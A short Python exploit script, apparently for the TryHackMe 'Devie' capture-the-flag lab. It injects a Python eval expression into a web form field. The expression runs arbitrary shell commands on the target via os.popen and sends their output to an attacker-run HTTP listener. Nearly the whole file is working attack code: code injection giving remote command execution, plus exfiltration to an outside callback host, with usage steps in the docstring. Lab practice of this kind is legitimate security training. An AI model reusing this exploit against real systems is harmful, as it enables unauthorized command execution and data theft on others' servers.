#!/usr/bin/env python3
"""Devie TryHackMe lab-only HTTP callback command helper.

Start a listener first on the AttackBox:
    python3 -m http.server 8000

Then run this script in another AttackBox terminal:
    python3 devie_cmd.py 'id; pwd; ls -la /home'

The server receives short, URL-encoded command output in its request log.
The target often returns HTTP 500 after the callback; this is expected.
"""

import sys
import urllib.error
import urllib.parse
import urllib.request

TARGET_URL = "http://10.81.163.86:5000/"
CALLBACK_PREFIX = "http://10.81.89.1:8000/?out="


def main():
    if len(sys.argv) < 2:
        raise SystemExit("Usage: python3 devie_cmd.py 'id; pwd; ls -la /home'")

    # This is an intentionally vulnerable CTF application, not a general scanner.
    command = " ".join(sys.argv[1:]) + " 2>&1"
    expression = (
        "2+(__import__('urllib.request',fromlist=['urlopen']).urlopen("
        f"{CALLBACK_PREFIX!r}+"
        "__import__('urllib.parse',fromlist=['quote']).quote("
        f"__import__('os').popen({command!r}).read()"
        ")).status-200)"
    )
    data = urllib.parse.urlencode({"xa": "1", "xb": expression}).encode()

    try:
        with urllib.request.urlopen(TARGET_URL, data=data, timeout=15) as response:
            print("Target HTTP status:", response.status)
    except urllib.error.HTTPError as error:
        print("Target HTTP status:", error.code)
        print("HTTP 500 is expected when the app later casts the injected input to int.")
    except urllib.error.URLError as error:
        print("Connection error:", error.reason)


if __name__ == "__main__":
    main()
